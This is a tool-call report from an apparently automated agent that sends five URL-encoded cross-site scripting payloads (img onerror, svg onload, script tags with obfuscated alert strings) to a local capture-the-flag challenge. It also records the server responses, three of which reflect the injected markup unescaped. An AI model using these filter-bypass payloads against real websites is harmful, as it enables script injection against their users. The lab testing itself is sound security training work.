# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-1
- **Identifier**: page_xss_bypass_test
- **Call ID**: 3EfK73qT5Po60cvaou2IVr3UYuN

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32865
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('X'%2B'SS')%3E
    /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('XXSSSS')%3E
    /page?name=%3Csvg/onload%3Dalert('X'%2B'SS')%3E
    /page?name=%22%3E%3Cscript%3Ealert('X'%2B'SS')%3C/script%3E
    /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('X%5Cx53S')%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/5] /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('X'%2B'SS')%3E -> Status: 200, Size: 937 bytes
[info] [5/5] /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('X%5Cx53S')%3E -> Status: 200, Size: 937 bytes
[info] [2/5] /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('XXSSSS')%3E -> Status: 200, Size: 937 bytes
[info] [3/5] /page?name=%3Csvg/onload%3Dalert('X'%2B'SS')%3E -> Status: 500, Size: 290 bytes
[info] [4/5] /page?name=%22%3E%3Cscript%3Ealert('X'%2B'SS')%3C/script%3E -> Status: 500, Size: 290 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2176617290.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('X'%2B'SS')%3E
Status: 200
Size: 937 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:06:52 GMT
Content-Length: 937


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><img src=x onerror=alert('X'+'SS')>">
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('X%5Cx53S')%3E
Status: 200
Size: 937 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:06:52 GMT
Content-Length: 937


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><img src=x onerror=alert('X\x53S')>">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert('XXSSSS')%3E
Status: 200
Size: 937 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:06:52 GMT
Content-Length: 937


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><img src=x onerror=alert('XXSSSS')>">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%3Csvg/onload%3Dalert('X'%2B'SS')%3E
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:06:52 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>


--- Request #4 ---
Path: /page?name=%22%3E%3Cscript%3Ealert('X'%2B'SS')%3C/script%3E
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:06:52 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3...   200      937       
[info] 5      /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3...   200      937       
[info] 2      /page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3...   200      937       
[info] 3      /page?name=%3Csvg/onload%3Dalert('X'%2B'SS')%3E    500      290       
[info] 4      /page?name=%22%3E%3Cscript%3Ealert('X'%2B'SS'...   500      290       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
